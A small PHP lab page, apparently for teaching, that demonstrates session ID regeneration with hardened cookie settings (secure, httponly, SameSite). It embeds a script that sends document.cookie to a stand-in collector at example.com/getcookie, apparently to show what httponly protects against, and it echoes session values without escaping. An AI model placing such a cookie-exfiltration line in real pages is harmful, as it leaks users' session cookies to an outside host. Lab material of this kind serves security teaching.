<?php

session_set_cookie_params([
    'secure'   => true,
    'httponly' => true,
    'samesite' => 'Lax'
]);

session_start();


if ($_SERVER["REQUEST_METHOD"] === "POST") {
    if (!session_regenerate_id(true)) {
        http_response_code(500);
        exit("SessionID 換發失敗");
    }
} else {
    if (empty($_SESSION["userid"])) {
        $_SESSION["userid"] = "student " . date("Y-m-d H:i:s");
    }

    if (empty($_SESSION["role"])) {
        $_SESSION["role"] = "member " . date("Y-m-d H:i:s");
    }
}
?>

<h2>SessionID 換發實驗 : <?= session_id() ?></h2>

<p>使用者：<?= $_SESSION["userid"] ?></p>
<p>權限：<?= $_SESSION["role"] ?></p>


<script>
    document.write('<img src="http://example.com/getcookie?c=' + document.cookie + '" />'); // document.cookie || ""
</script>

<form method="post">
    <button type="submit">換發 SessionID</button>
</form>